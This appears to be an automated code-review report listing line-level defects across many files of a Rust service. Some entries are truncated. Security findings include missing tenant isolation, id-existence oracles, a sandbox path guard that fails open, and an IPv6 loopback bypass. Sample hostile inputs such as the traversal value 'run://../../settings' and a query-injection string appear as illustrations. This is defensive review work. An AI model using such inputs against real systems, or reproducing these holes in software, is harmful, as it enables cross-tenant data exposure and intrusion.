- [853](src/company_os/canonical_promotion.rs:853) **security**: The GET handler does no company principal check and no verify_company. Any transport-bearer holder can list any tenant's promoted memory titles and doc paths.
- [1284](src/company_os/canonical_promotion.rs:1284) **misleading**: The test comment says `revalidate_mutation_admission_tx` re-derives the principal and refuses a mismatch, but the handler deliberately does not call that helper (see lines 489-497). The comment describes code that is not on this path.
- [1389](src/company_os/canonical_promotion.rs:1389) **swallowed-error**: A failure to stamp `canonical_doc_path` on self_improvement_skills after a successful git commit is dropped with no log, unlike the neighbouring error arms, which warn.

### `src/company_os/capability_integrity.rs`

- [137](src/company_os/capability_integrity.rs:137) **dead-code**: This arm is unreachable because required_capability_refs already filters to the five kinds. It is also fail-open: a kind added to that filter without a match arm would resolve as present.

### `src/company_os/claim_preparation.rs`

- [560](src/company_os/claim_preparation.rs:560) **swallowed-error**: The claim_offer_expired refusal raised by bead_outbox is converted to a Conflict without `append_refusal_event_tx`, while the same reason at line 540 is persisted. This breaks the 'every claim refusal must land here' invariant documented at line 187.

### `src/company_os/code_mode_driver.rs`

- [338](src/company_os/code_mode_driver.rs:338) **dead-code**: No caller passes Executed or TransportFailed to receipt(): both completion receipts go through receipt_with_evidence directly (lines 925 and 1005). The Executed and TransportFailed arms that synthesize outcome/cleanup here are unreachable.
- [1082](src/company_os/code_mode_driver.rs:1082) **misleading**: The wait tool schema advertises max_tokens, and WaitArguments parses it, but wait() only uses cell_id, yield_time_ms and terminate. The parameter has no effect.

### `src/company_os/code_mode_transport.rs`

- [253](src/company_os/code_mode_transport.rs:253) **logic-error**: The tool_result cell-id check (and the execute cell_id check above it) runs only after the POST has already succeeded. A mismatched tool result has already been delivered to the executor when this returns Err, so the guard cannot prevent what it names.
- [316](src/company_os/code_mode_transport.rs:316) **logic-error**: A frame with no line, no eof and no pending (e.g. {} or {"stop":...}) panics in debug builds but spins silently in release, re-polling until the driver deadline. The malformed reply should be returned as an error.

### `src/company_os/coding_primitives.rs`

- [37](src/company_os/coding_primitives.rs:37) **security**: The resource id is interpolated into console routes without percent-encoding or character validation. run://../../settings yields /workspace/runs/../../settings, and evidence://x&tab=other injects or overrides query parameters in the navigation target.

### `src/company_os/coding_worker_adapter.rs`

- [26](src/company_os/coding_worker_adapter.rs:26) **misleading**: The module doc still lists the NDJSON worker spawn with exec allowlists and the http_worker re-entry wiring as deferred. coding_worker_runtime.rs now implements both on top of admit_run/AdapterSession (HSM_CODING_WORKER_EXEC_ALLOWLIST, BridgeReentry).
- [426](src/company_os/coding_worker_adapter.rs:426) **logic-error**: Bounds are checked after orchestrator.accept() has already advanced the validator, and on a Bounds error expected_new is not incremented. If a caller keeps ingesting, expected_new lags the orchestrator and every later frame looks like a retransmit, escaping bound accounting (the current runtime caller breaks on error,…
- [1080](src/company_os/coding_worker_adapter.rs:1080) **misleading**: Frame 0 is "hello" (5+32=37 <= 40) and does not exceed the bound. It is the second frame (8+32, cumulative 77) that trips it, so the comment misdescribes the test.

### `src/company_os/coding_worker_runtime.rs`

- [743](src/company_os/coding_worker_runtime.rs:743) **security**: The nesting guard runs in one direction only. A clone_root inside scratch_root (or a workspace inside scratch_root) passes, and the scratch subpath's file-write* grant then silently makes the 'read-only to the CLI' clone writable.
- [830](src/company_os/coding_worker_runtime.rs:830) **security**: The comment above says the governed workspace must never be writable in the attended tier, but the guard only rejects a clone inside the workspace. A workspace nested inside the writable clone or scratch root is accepted, and the attended session could then write the governed workspace.
- [1774](src/company_os/coding_worker_runtime.rs:1774) **misleading**: This says the vendor CLI 'may write to' the clone, but the sandbox makes the clone read-only to the CLI, and only the out-of-process executor writes there. This is the same stale pre-split description as line 690.
- [2765](src/company_os/coding_worker_runtime.rs:2765) **misleading**: The comment says HOME lives inside the writable clone and is 'thrown away with the clone'. The code a few lines later (and its own comment at 2772) puts HOME in scratch_root precisely because the clone is read-only, and the clone is kept while scratch is deleted.
- [3990](src/company_os/coding_worker_runtime.rs:3990) **misleading**: There is no `run_hardened_worker` anywhere in src (grep finds only this comment). The validation lives in execute_coding_worker_in_workspace.

### `src/company_os/colgrep_bridge.rs`

- [134](src/company_os/colgrep_bridge.rs:134) **dead-code**: workspace_search_bin, workspace_search_enabled (117) and configured_workspace_search_backend_name (57) have no references anywhere in the repository. Their selection logic (for example returning colgrep_bin() on Auto/Err) is never exercised.
- [308](src/company_os/colgrep_bridge.rs:308) **dead-code**: The doc says it is retained 'for callers that still use the historical ColGREP name', but grep finds no caller in src, crates, tests, or benches. It is a pure forwarding wrapper with no users.
- [511](src/company_os/colgrep_bridge.rs:511) **security** *(plausible)*: The caller-supplied query goes in as a bare positional argument with no `--` separator, here and in zvec_search_command at 623. A query starting with '-' is parsed as a backend option (for example overriding the `--refresh off` that the locking design relies on).
- [808](src/company_os/colgrep_bridge.rs:808) **concurrency**: On timeout only the direct child is killed, then the stdout/stderr reader threads are joined without a bound. If zg (a Node CLI) or colgrep left a grandchild holding the pipes, join blocks forever and the advertised timeout does not bound the request.

### `src/company_os/compaction_guidelines.rs`

- [230](src/company_os/compaction_guidelines.rs:230) **misleading**: Nothing sizes the 600-char cap to the keyword position. A needed span whose keyword appears after char 600, or gets altered by redaction, loses it on persist, so replay_proposal_tx (which replays the stored, truncated pair) fails a proposal that would have passed on the original pair.
- [242](src/company_os/compaction_guidelines.rs:242) **misleading**: The doc says 'Redaction runs over every free-text field', but expected_keywords, missed_keywords and task_id are copied verbatim. The derived rule pattern, stored unredacted in the patch and in compaction_guidelines, is one of those keywords, and compacted_response and failing_step are redacted but never length-bounde…
- [337](src/company_os/compaction_guidelines.rs:337) **logic-error**: The snapshot refresh runs after tx.commit(), so a load or write failure makes apply_proposal (and deactivate_guideline at line 463) return Err for a change that was already committed. A caller that retries then gets 'not a replay-passed compaction guideline', and the on-disk snapshot stays stale.
- [504](src/company_os/compaction_guidelines.rs:504) **dead-code**: This function has no callers anywhere in src/, crates/ or tests/. Its doc says it runs 'while the generic effectiveness sweep holds its transaction', but the sweep in self_improvement.rs never references this module's rollback helpers.
- [1048](src/company_os/compaction_guidelines.rs:1048) **logic-error**: The input is 5,000 'x' characters, which redact_text returns unchanged, so this equality holds whether or not redaction runs. The 'redaction runs over free text' assertion cannot fail.

### `src/company_os/company_memory.rs`

- [268](src/company_os/company_memory.rs:268) **security**: fetch_memory_rows_ordered loads full rows (title and body) by id with no company_id predicate, so tenant isolation for the hybrid-search result depends entirely on hybrid_search_memory_debug never returning a foreign id. Every other read in this file also filters on company_id.
- [348](src/company_os/company_memory.rs:348) **logic-error**: The guard compares BYTE length and then keeps 512 CHARACTERS, so a multibyte query can still be up to about 2 KiB. The two units do not match.
- [356](src/company_os/company_memory.rs:356) **logic-error**: The pattern is used with ESCAPE '\\' but a literal backslash in the query is never escaped. A search for `foo\` becomes `%foo\%`, which matches a literal '%', and `a\b` matches 'ab', so the fallback ILIKE search silently misreads user input.
- [743](src/company_os/company_memory.rs:743) **logic-error**: The error says broadcast is 'only valid for shared scope', but only agent scope is rejected, so project-scoped broadcast rows are accepted. patch_memory can also set kind=broadcast on an agent-scoped entry with no scope check, and the DB has no pairing constraint.
- [749](src/company_os/company_memory.rs:749) **security**: The agent and project existence checks run on the bare pool before memory_mutation_guard_tx authenticates the caller. An unauthenticated request can tell 'company_agent_id not in company' / 'project_id not in company' (400) apart from an auth refusal, which makes these checks an id-existence oracle.
- [1021](src/company_os/company_memory.rs:1021) **swallowed-error**: The comment says 'The refusal receipt must survive the refused mutation transaction', but the receipt INSERT result is discarded with `let _ =`, so a failed audit write disappears silently. The same pattern repeats at line 1034 for memory_patch_candidate_refused.
- [1292](src/company_os/company_memory.rs:1292) **misleading**: The query orders broadcast rows first, then by updated_at, so with the default limit of 1 the injected row is the newest broadcast, not the newest entry. Both this header and the entry-limit doc ('single most recent entry only') describe the wrong row.
- [1646](src/company_os/company_memory.rs:1646) **dead-code**: expand_via_graph has no callers in src/, crates/ or tests/. It is about 70 lines of recursive-CTE graph scoring kept alive by an allow(dead_code) that points at a lane that never wired it.

### `src/company_os/company_memory_hybrid.rs`

- [122](src/company_os/company_memory_hybrid.rs:122) **misleading**: `ollama_embed_text` sends requests to an OpenAI-compatible `/v1/embeddings` endpoint whenever HSM_EMBED_BACKEND=openai/lmstudio. Both the doc comment and the function name say Ollama.
- [1041](src/company_os/company_memory_hybrid.rs:1041) **misleading**: A BTreeMap's first key is the lexicographically smallest cache key (effectively the smallest company UUID), not the oldest entry. Eviction is not LRU/FIFO: the same tenant is evicted over and over, and its cache thrashes. The same pattern is at line 1218.
- [1483](src/company_os/company_memory_hybrid.rs:1483) **dead-code**: Neither SQL variant in fts_scored_ids uses `$3`. The LIKE pattern that callers build and escape (lines 2351-2355 and 2492-2496) is bound and then ignored.
- [1925](src/company_os/company_memory_hybrid.rs:1925) **logic-error**: Community synthesis runs on the first 2000 latest entries by UUID order, an arbitrary subset unrelated to the query. In larger tenants the global-synthesis channel silently ignores most of the corpus.
- [2105](src/company_os/company_memory_hybrid.rs:2105) **logic-error**: Substring matching runs against summary text where every line starts with `[memory:<uuid>]`. A query token like "memory", or any hex fragment such as "dead" or "face", scores a point for unrelated communities.
- [2186](src/company_os/company_memory_hybrid.rs:2186) **misleading**: Failed candidates get score 0.0 and are then sorted descending, so they drop below every candidate that scored successfully. They do not keep their original rank.
- [2394](src/company_os/company_memory_hybrid.rs:2394) **misleading**: The caller-supplied `surface` (company_memory.rs:337 and memory_engine.rs:1938 set it from the `surface` query param) is always overwritten by the route plan, so `?surface=` has no effect on hybrid search. The company_memory FTS fallback still honors the requested surface, so the two paths disagree.
- [2538](src/company_os/company_memory_hybrid.rs:2538) **swallowed-error**: A SQL failure in the primary lexical channel is logged only at debug level and becomes an empty channel, so the search returns Ok with whatever dense or recency results remain. Operators get no signal that lexical retrieval is broken.
- [2739](src/company_os/company_memory_hybrid.rs:2739) **magic-constant**: The rerank slate is hardcoded to 80 while the route plan computes and reports `budgets.rerank_candidates` (at most 40), which nothing reads. Telemetry therefore shows a budget that execution does not follow.
- [2743](src/company_os/company_memory_hybrid.rs:2743) **security**: This rerank text fetch is the only query in the module with no `company_id` predicate (it relies on ids already being scoped), and its error is dropped by `.unwrap_or_default()`. On failure, the builtin path scores every id 0.0 and still reports reranked=true.

### `src/company_os/company_navigator/context.rs`

- [1114](src/company_os/company_navigator/context.rs:1114) **logic-error**: `len()` counts bytes, but the error says "1..256 characters", so a non-ASCII selector is rejected well under 256 characters. `search_context` (line 1245) counts chars, so the two checks are inconsistent.

### `src/company_os/company_navigator/coverage.rs`

- [281](src/company_os/company_navigator/coverage.rs:281) **misleading**: `failing` is also set when `status == "error"` (line 105), and `failed_after_success` (line 90) is true when the connector has never succeeded. This message can therefore claim a failure newer than a success that does not exist.
- [325](src/company_os/company_navigator/coverage.rs:325) **misleading**: `gap_rows` is called with LIMIT 10, so `capability_gaps.open` never reports more than 10 however many distinct open gaps exist.

### `src/company_os/company_navigator/lifecycle.rs`

- [515](src/company_os/company_navigator/lifecycle.rs:515) **logic-error**: This checks the length in bytes, but the published input_schema (`maxLength: 256`) and the error text ("1..256 characters") both mean characters. Non-ASCII references such as accented property names are rejected well before 256 characters; evidence_refs has the same problem at line 546.
- [535](src/company_os/company_navigator/lifecycle.rs:535) **swallowed-error**: If evidence_refs is present but is not an array (for example a single string), it is silently treated as no evidence instead of being rejected. The plan then records "- none supplied" even though the caller supplied evidence.

### `src/company_os/company_navigator/mod.rs`

- [434](src/company_os/company_navigator/mod.rs:434) **misleading**: An entity kind with no known domain (for example "company" on every native tool) gets store null and status "unknown" but is still reported as binding "resolved". The explain output therefore contradicts itself.

### `src/company_os/company_ralph.rs`

- [331](src/company_os/company_ralph.rs:331) **logic-error**: `pos` is a byte offset found in `line.to_uppercase()` but is used to slice the original `line`. When earlier characters change UTF-8 length on uppercasing (for example 'ı', 'ﬁ', 'ǰ'), the offset is wrong: the slice either returns the wrong text or panics on a non-character boundary.

### `src/company_os/company_resilience.rs`

- [186](src/company_os/company_resilience.rs:186) **logic-error**: failed_runs_24h counts error runs by `started_at`, while terminal_runs_7d uses `finished_at`. A long run that started more than 24h ago and failed a minute ago is left out of the failure pressure signal.
- [610](src/company_os/company_resilience.rs:610) **stub-or-fake**: The outcome_evidence capability is hardcoded as "available", even when the company has no terminal receipt head (the sequence is coalesced to 0 and updated_at is null). The same report claims `unknownEvidenceNeverCountsAsCapabilityHealthy: true`.

### `src/company_os/company_resilience/attractor.rs`

- [257](src/company_os/company_resilience/attractor.rs:257) **misleading**: `prior` is ordered newest-first, so `.rev().find` picks the oldest sample in the convergence window rather than the previous one. That value is persisted as `previousDistance` and in the `previous_distance` column, so the name does not describe what is stored.
- [352](src/company_os/company_resilience/attractor.rs:352) **misleading**: The measurement transaction runs at default READ COMMITTED, so each of the dozen load_observation queries sees its own snapshot. The payload still records one `databaseSnapshot` from pg_current_snapshot, which implies a coherent snapshot that the read report only guarantees under REPEATABLE READ.

### `src/company_os/company_resilience/commands.rs`

- [534](src/company_os/company_resilience/commands.rs:534) **misleading**: This resourceKind allowlist is stale: migration 20260823033000 added 'artifact' to the DB CHECK, and output_lineage.rs writes 'artifact' rows. The manual attribution command still rejects a kind the schema and producer accept.
- [639](src/company_os/company_resilience/commands.rs:639) **logic-error**: boundedActions are validated and deduplicated after trimming (require_enum trims), but the untrimmed values are stored. A padded action like " notify_operator " passes Rust validation, then fails the DB `<@` CHECK and comes back as a 500 instead of a 400.
- [853](src/company_os/company_resilience/commands.rs:853) **logic-error**: The overshoot approval is bound by exact serde_json Value equality, so an approval that writes an equivalent timestamp format (+00:00 vs Z, different precision) or an integer boundary (1 vs 1.0) is rejected. register_response_policy parses and compares these fields semantically instead.
- [964](src/company_os/company_resilience/commands.rs:964) **logic-error**: Requiring |allowedActions| <= maxAlertsPerProposal means a policy cannot allow more actions than its per-proposal cap. Since proposal actions are unique and a subset of the allowed set, the activation-time cap check at line 1163 can never bind.
- [1478](src/company_os/company_resilience/commands.rs:1478) **dead-code**: The episode function returns to_jsonb(company_resilience_episodes row), whose key is 'id', never 'episode_id'. This lookup never matches, and the episode subject id actually comes from the following `.get("id")` fallback.

### `src/company_os/company_resilience/definitions.rs`

- [358](src/company_os/company_resilience/definitions.rs:358) **dead-code**: This check is unreachable: lines 351-355 already returned for any schema other than ATTRACTOR_SCHEMA_V1 before deserializing.
- [416](src/company_os/company_resilience/definitions.rs:416) **slop**: This no-op binding exists only to silence the never-read warning. RequiredCapabilityStatus is parsed but its value is never used by any validation or consumer.

### `src/company_os/company_resilience/detector.rs`

- [67](src/company_os/company_resilience/detector.rs:67) **misleading**: These metrics are computed from the agent_runs table (load_work_pressure), not company_run_lifecycle_events. Yet this string is enforced as the required evidenceSource for approved detector conditions and shown as the 'authoritativeSource'.
- [272](src/company_os/company_resilience/detector.rs:272) **misleading**: 'do_not_open' names what to do when evidence is missing, but here it gates opening at all, even with complete evidence. Registration only permits this value, so the check is a tautology today, and any future behavior value would silently disable the detector.

### `src/company_os/company_resilience/records.rs`

- [115](src/company_os/company_resilience/records.rs:115) **logic-error**: The registry's 'lastCrossing' is keyed on (key, version) without threshold_owner, while the producer tracks sides per (owner, key, version). A manual crossing recorded under another owner with the same key and version can therefore be shown as the registry entry's last crossing.

### `src/company_os/company_resilience/thresholds.rs`

- [551](src/company_os/company_resilience/thresholds.rs:551) **misleading**: Both `source` and `actor` are bound to $13 (threshold.producer), so the threshold's authoritative source (e.g. 'company_autonomy_policies.max_concurrent_runs') is never persisted. Crossing history then reports the reconciler name as the source.

### `src/company_os/company_search.rs`

- [233](src/company_os/company_search.rs:233) **security**: The Memory snippet projects raw `body` even for rows with contains_pii=true, whose redacted_body column exists to replace it. The Document source in the same search deliberately redacts, and a test asserts that, so unified search is inconsistent about PII (list_memory also returns the raw body).
- [416](src/company_os/company_search.rs:416) **misleading**: There are now 11 kinds (6 indexed plus 5 supplemental), so the stale count understates the per-request query fan-out this comment is reasoning about.
- [686](src/company_os/company_search.rs:686) **logic-error**: The drift test checks the Memory expression against a superseded migration whose index was dropped and replaced in 20260411100000. Its trim-trailing-')' plus `contains` check also passes whenever the index expression merely extends the query's, so it cannot catch the mismatch it was written to catch.

### `src/company_os/company_search/supplemental.rs`

- [102](src/company_os/company_search/supplemental.rs:102) **dead-code**: SearchKind::href ignores href_ref for Activity (and for Document and Connector), so this projected task_id (and the source_uri and connector_key refs) is fetched and discarded. Activity hits link to `?event=` rather than the task.
- [106](src/company_os/company_search/supplemental.rs:106) **logic-error**: Matching runs against the serialized JSON, including key names, so common words such as "status", "task" or "id" match nearly every event. Combined with the flat 0.5 score, activity rows flood the merged results.

### `src/company_os/company_skills.rs`

- [493](src/company_os/company_skills.rs:493) **logic-error**: The self-dependency check is case-sensitive while duplicate-dependency detection lowercases, so `Release-Audit` depending on `release-audit` passes validation.

### `src/company_os/company_skills/expression_pack.rs`

- [376](src/company_os/company_skills/expression_pack.rs:376) **security**: The task is loaded by bare id across all companies before the read-principal check. An unauthenticated caller gets 404 for a nonexistent task and 401 for an existing one, which reveals whether any company's task id exists.
- [550](src/company_os/company_skills/expression_pack.rs:550) **slop**: The assertion compares projection_digest of the same literal value with itself, so it cannot fail and does not test stability of the real projection digest.

### `src/company_os/config_contract.rs`

- [176](src/company_os/config_contract.rs:176) **misleading**: names_defined_in calls read_to_string on the whole env file, so every secret value is read into memory; only the returned data is limited to names.
- [186](src/company_os/config_contract.rs:186) **logic-error**: `FOO=` with an empty value counts as defined, so the report shows the variable as set and not unsatisfied. Runtime readers such as connector_oauth::env_value treat empty values as unset.

### `src/company_os/connector_oauth.rs`

- [124](src/company_os/connector_oauth.rs:124) **security**: take() and saved() compare the OAuth state with constant_time_eq, but pending_mut (and receive's scan at line 141) use plain `!=`/`==`. The constant-time discipline is only partially applied to the same secret.
- [652](src/company_os/connector_oauth.rs:652) **security**: The catch-all includes Ok(None), so a connector with no registry row at all (for example a deleted platform row) is treated as an available OAuth connector. The registry gate fails open rather than closed.
- [1091](src/company_os/connector_oauth.rs:1091) **swallowed-error**: record_refusal silently drops the connector_oauth_refused governance event when begin, set_tenant_context, the insert or the commit fails. Refused OAuth attempts can vanish from the audit ledger with no log line.

### `src/company_os/connector_oauth/providers.rs`

- [264](src/company_os/connector_oauth/providers.rs:264) **security**: url::Url::host_str returns IPv6 literals with brackets ("[::1]"), which do not parse as IpAddr. `https://[::1]` therefore passes the "public origin only" check that rejects 127.0.0.1.

### `src/company_os/connectors.rs`

- [364](src/company_os/connectors.rs:364) **dead-code**: The count fields computed here and in the registry branch (lines 722-726) are unconditionally overwritten after merge_catalog (lines 740-743). The three map parameters of static_catalog_templates and that first computation are dead.
- [1009](src/company_os/connectors.rs:1009) **logic-error**: Lines 923-934 deliberately leave token_refresh_status unset when there is no access or refresh token, but the INSERT branch coerces NULL to 'ok'. A brand-new account with no credentials is therefore reported with token refresh status 'ok'.
- [1024](src/company_os/connectors.rs:1024) **logic-error**: When a caller supplies a replacement auth_state without an access_token, access_hint is NULL and COALESCE keeps the old hint. The account keeps advertising an access token hint that no longer exists in the vault.
- [1874](src/company_os/connectors.rs:1874) **logic-error**: If the supplied session_key does not exist, the lookup returns None and allowed_toolkits is empty, which the filter treats as no restriction. Discovery for a nonexistent or mistyped session fails open to the full catalog instead of reporting the missing session.

### `src/company_os/context_map_peek.rs`

- [77](src/company_os/context_map_peek.rs:77) **logic-error**: Substring matching against short names like "read" and "grep" classifies unrelated tools (for example anything containing "thread" or "spreadsheet") as orientation tools, so their inputs and outputs leak into the proposed context map.
- [237](src/company_os/context_map_peek.rs:237) **dead-code**: The doc says this pool wrapper is retained for the complete-trace writer, but nothing in src/, crates/, or tests/ calls it. The only caller of the _tx variant is trace_derivation_reconciler.

### `src/company_os/context_policy.rs`

- [13](src/company_os/context_policy.rs:13) **misleading**: The code adds base_score*2 per matching foreground tag, so several tags stack beyond 3x and a base score of 0 gets no boost. Nothing forces foreground chunks into the top-k, so "always appear" is false.
- [804](src/company_os/context_policy.rs:804) **logic-error**: The preview takes 120 chars, but the ellipsis test uses byte length. Multibyte text shorter than 120 chars gets a spurious truncation marker.

### `src/company_os/context_repo.rs`

- [145](src/company_os/context_repo.rs:145) **misleading**: The contract advertises manifest notes_globs, but post_publish ignores the manifest globs and publishes every *.md under notes/. The field has no effect anywhere.
- [342](src/company_os/context_repo.rs:342) **concurrency**: A synchronous directory walk and up to 4 MiB of std::fs reads (plus the create_dir_all/write calls in post_ensure) run directly on the async executor thread with no spawn_blocking.
- [344](src/company_os/context_repo.rs:344) **swallowed-error**: WalkDir errors, such as unreadable subdirectories, are dropped silently. The publish succeeds with a content hash that omits those notes and gives no indication anything was skipped.
- [449](src/company_os/context_repo.rs:449) **misleading**: A memory-admission policy denial is reported as HTTP 500 "Internal database error". The sibling promotion route returns 409 memory_admission_denied for the same condition.
- [475](src/company_os/context_repo.rs:475) **slop**: The supersedes-edge id is fetched with RETURNING only to be discarded on this line; execute() would do.

### `src/company_os/control_plane.rs`

- [403](src/company_os/control_plane.rs:403) **misleading**: eligibility_internal folds BadRequest, NotFound, and Conflict (for example unsatisfied dependencies) into the same detail, and every one is labelled NotAuthorized. Clients are told they lack authority when the work simply isn't claimable.

### `src/company_os/control_plane/projection.rs`

- [554](src/company_os/control_plane/projection.rs:554) **stub-or-fake**: All four ProjectionFreshness entries are hardcoded to `stale: false` with no computation behind them, so this signal can never actually report staleness even though the type exists to carry that information. It happens to be correct here only because the projection is always read synchronously under a row lock in the …

### `src/company_os/cxo_insights.rs`

- [162](src/company_os/cxo_insights.rs:162) **copy-paste**: Unlike its siblings promote_dashboard and install_check, this handler never calls verify_company(pool, company_id) before mutating, so a request against a nonexistent company only surfaces later as a generic 'dashboard not found' 404 from the zero-rows-affected check rather than a company-not-found error. Looks like a…

### `src/company_os/decision_calibration.rs`

- [347](src/company_os/decision_calibration.rs:347) **dead-code**: run_id is destructured out of row.run_id only to be immediately discarded; the preceding `let Some(run_id) = row.run_id else { ... }` already fully expresses the presence check, so this line binds and drops a value that is never used for anything.

### `src/company_os/desktop_control.rs`

- [966](src/company_os/desktop_control.rs:966) **dead-code**: Every non-null postcondition is already rejected a few lines above (desktop_postcondition_unsupported), and JSON null deserializes Option<Value> to None, so via the real HTTP surface postcondition_digest is always None; the digest computation, binding field, and DB column for postconditions are dead weight that only a…

### `src/company_os/dialogue_api.rs`

- [893](src/company_os/dialogue_api.rs:893) **misleading**: record_dialogue_intent_tx's idempotency lookup for a fork keys only on (session_id, new_session_id), not on event_id, so if a first fork attempt commits its request-intent receipt but fails before store.fork_to actually runs, a retry with a different event_id for the same new_session_id will replay the stale intent re…

### `src/company_os/dialogue_migration.rs`

- [127](src/company_os/dialogue_migration.rs:127) **swallowed-error**: If `session.id` (a plain, type-unenforced `String`) is ever not a parseable UUID, this silently mints a brand-new random thread_id instead of failing, so repeated `refresh_store` calls on the same non-UUID-id session each produce a different thread_id with no error surfaced. `Session::new` always sets a UUID id today,…

### `src/company_os/eval_packs.rs`

- [892](src/company_os/eval_packs.rs:892) **dead-code**: `list_kill_criteria` always reports `firing_count` as null even though the just-fetched `items`/`rows` already carry a per-row `firing` boolean that could trivially be counted; the field name promises a computed count but the value is dead and permanently misleading to any client reading it.

### `src/company_os/execution_controller.rs`

- [3258](src/company_os/execution_controller.rs:3258) **slop**: This test and three siblings (`post_lock_fence_precedes_every_owned_operation_mutation`, `harness_lifecycle_uses_task_before_run_lock_order`, `harness_success_transaction_uses_two_checked_transactional_appends`) verify lock/commit ordering by re-reading this file's own source text and comparing substring offsets of ca…

### `src/company_os/execution_intent.rs`

- [173](src/company_os/execution_intent.rs:173) **logic-error**: `principal_subject_ref` is the `Debug` rendering of `origin`, whose own reference fields (`connector_ref`/`scheduler_ref`/`caller_ref`/`grant_ref`) are independently allowed up to `MAX_EXTERNAL_REFERENCE_BYTES` (1024 bytes) by `valid_origin`; the `server:{:?}` wrapper adds enough extra text that a near-maximum-length …
- [638](src/company_os/execution_intent.rs:638) **logic-error**: When an `OperationSpec` has `requires_idempotency: false`, the idempotency key normalizes to an empty string, which feeds directly into `intent_id`'s hash of `company_id + operation.key + idempotency_key`; every distinct non-idempotent call for the same company/operation would then collide on the same `intent_id`, mak…

### `src/company_os/execution_log.rs`

- [213](src/company_os/execution_log.rs:213) **dead-code**: Never called anywhere in the repo; the scheduler runtime appends EXECUTABLE_PLAN_STEP_RESULT_EVENT directly via execution_log::append_tx inside its own shared transaction (executable_plan_runtime.rs:1806-1814) instead of using this wrapper.
- [231](src/company_os/execution_log.rs:231) **dead-code**: Never called anywhere in the repo; the scheduler runtime appends EXECUTABLE_PLAN_STEP_EVIDENCE_EVENT directly via execution_log::append_tx (executable_plan_runtime.rs:1839-1847) instead of using this wrapper.
- [461](src/company_os/execution_log.rs:461) **dead-code**: Repo-wide grep finds zero call sites for this function (only next_seq_tx and next_seq_for_company_tx are used by callers); it is dead, untenant-scoped duplicate of the transactional sequence allocator.

### `src/company_os/extension_host_dispatch.rs`

- [28](src/company_os/extension_host_dispatch.rs:28) **magic-constant**: Every extension Exec invocation's sandbox image is pinned to the floating :latest tag rather than a digest or fixed version, so the actual sandbox contents can change silently between invocations of this security-sensitive execution boundary.

### `src/company_os/extension_platform.rs`

- [1374](src/company_os/extension_platform.rs:1374) **misleading**: omp_health() always reports ok: true regardless of enabled/configured/extensionRootPresent, unlike the sibling harness_health() whose ok field genuinely reflects state; an operator reading the extension doctor endpoint sees 'ok' even when OMP is not_configured or disabled.

### `src/company_os/extension_trust.rs`

- [693](src/company_os/extension_trust.rs:693) **dead-code**: This public function has no caller anywhere in the repository outside its own unit tests in this same file (confirmed by repo-wide grep), and its checks (trusted status, epoch match, kill switches) are a strict subset of what `verify_capability_token`/`verify_capability_token_tx` already perform for the live token-bas…

### `src/company_os/fleet_telemetry.rs`

- [125](src/company_os/fleet_telemetry.rs:125) **concurrency**: The per-install rate cap is enforced with a check-then-insert pattern (a plain SELECT count, then a later separate INSERT) with no lock or atomic guard, so concurrent requests from the same install_id arriving within the same instant can all read the same "recent" count and all pass the cap simultaneously, letting a b…

### `src/company_os/flywheel_calibration.rs`

- [627](src/company_os/flywheel_calibration.rs:627) **stub-or-fake**: This field is hardcoded to an empty array with no code anywhere in the module (or the rest of the crate) that ever populates it, and no test asserts anything about its contents; it reads as an unfinished placeholder shipped in a production advisory report.

### `src/company_os/flywheel_dynamics.rs`

- [275](src/company_os/flywheel_dynamics.rs:275) **misleading**: This top-level field is named as if it counts returned-and-eligible candidates, but it actually holds the total eligible candidate count (the same value exposed correctly a few lines later as exposureCoverage.eligibleCandidateDenominator); the "Returned" in the name misdescribes the value and could mislead a consumer …

### `src/company_os/flywheel_dynamics/outcome_attribution.rs`

- [31](src/company_os/flywheel_dynamics/outcome_attribution.rs:31) **logic-error**: clock_timestamp() is volatile and is invoked twice in the same query (once as the outcome-evaluation instant, once for the window's lower bound), so the two boundaries are not guaranteed to be the same instant, whereas the sibling load_window() query in flywheel_dynamics.rs uses the transaction-frozen now() for its wi…

### `src/company_os/flywheel_selector.rs`

- [824](src/company_os/flywheel_selector.rs:824) **logic-error**: returned_limit (bound to $2) is always clamp(1, MAX_RECOMMENDATIONS)'d in Rust before this query runs, and $2 is not referenced anywhere else in this query (FRONTIER_DEPENDENCY_GATE_SQL/EFFECTIVE_OPERATOR_OVERRIDE_SQL only use $1; result limiting happens via Rust-side ranked.truncate()), so this predicate is always tr…

### `src/company_os/flywheel_selector/canary_tests.rs`

- [516](src/company_os/flywheel_selector/canary_tests.rs:516) **misleading**: This case (and Held at lines 524-547) sets requires_human=true / inserts a hold override on the second task, which the base ready-task SQL query (t.requires_human=false / NOT EXISTS hold) removes from the candidate slate entirely, so plan_assignment_tx's pair_is_low_risk sees only 1 candidate and trivially returns fal…

### `src/company_os/flywheel_selector/exploration.rs`

- [122](src/company_os/flywheel_selector/exploration.rs:122) **swallowed-error**: If serializing score_components ever fails, the digest silently falls back to the digest of an empty array rather than propagating an error, which would make this candidate's slate/canary identity digest indistinguishable from one that genuinely has no score components; this feeds directly into the RNG-binding digests…

### `src/company_os/gateway.rs`

- [929](src/company_os/gateway.rs:929) **dead-code**: GatewayOutboundStatus::Queued.transition(GatewayOutboundAction::Claim) is called and its Ok value is discarded; the subsequent SQL hard-codes status='claimed' directly rather than using the computed value, so this call does nothing except redundantly re-check a match arm that is already statically guaranteed by the en…

### `src/company_os/governed_analytics.rs`

- [408](src/company_os/governed_analytics.rs:408) **misleading**: This fallback fires whenever max_age is not >= 0, including the case where both /freshness/as_of_column and /freshness/max_age_seconds ARE present but max_age_seconds happens to be negative; the failure message claims the policy "lacks" these fields when they are actually present but invalid, which would mislead an op…

### `src/company_os/hitl_scheduler.rs`

- [99](src/company_os/hitl_scheduler.rs:99) **misleading**: The struct-level `#[allow(dead_code)]` plus trailing comment claim `context` is kept only "for forward-compatibility," but `should_pause` (line 325) actively reads `body.context` to compute `decision_shape`, which gates `shape_bound` and therefore all learned-autonomy behavior — the comment is stale and misleadingly d…

### `src/company_os/http_companies.rs`

- [2924](src/company_os/http_companies.rs:2924) **swallowed-error**: The bootstrap_company_skills governance-event insert error is discarded, so a failed audit write for the skills-bootstrap action is invisible even though the function's own return value (imported count) implies the operation fully succeeded.
- [3480](src/company_os/http_companies.rs:3480) **swallowed-error**: Each per-label INSERT inside this transaction discards its error; if one fails for a reason other than the handled duplicate key, Postgres aborts the transaction and every later iteration silently no-ops until the trailing SELECT surfaces a generic "transaction aborted" error, hiding which label actually caused the fa…
- [4010](src/company_os/http_companies.rs:4010) **magic-constant**: The divisor 6 (presumably an expected number of connector types) has no name, comment, or constant explaining its origin, so a future change to how many connector types exist would silently skew this setup_completion_rate percentage.
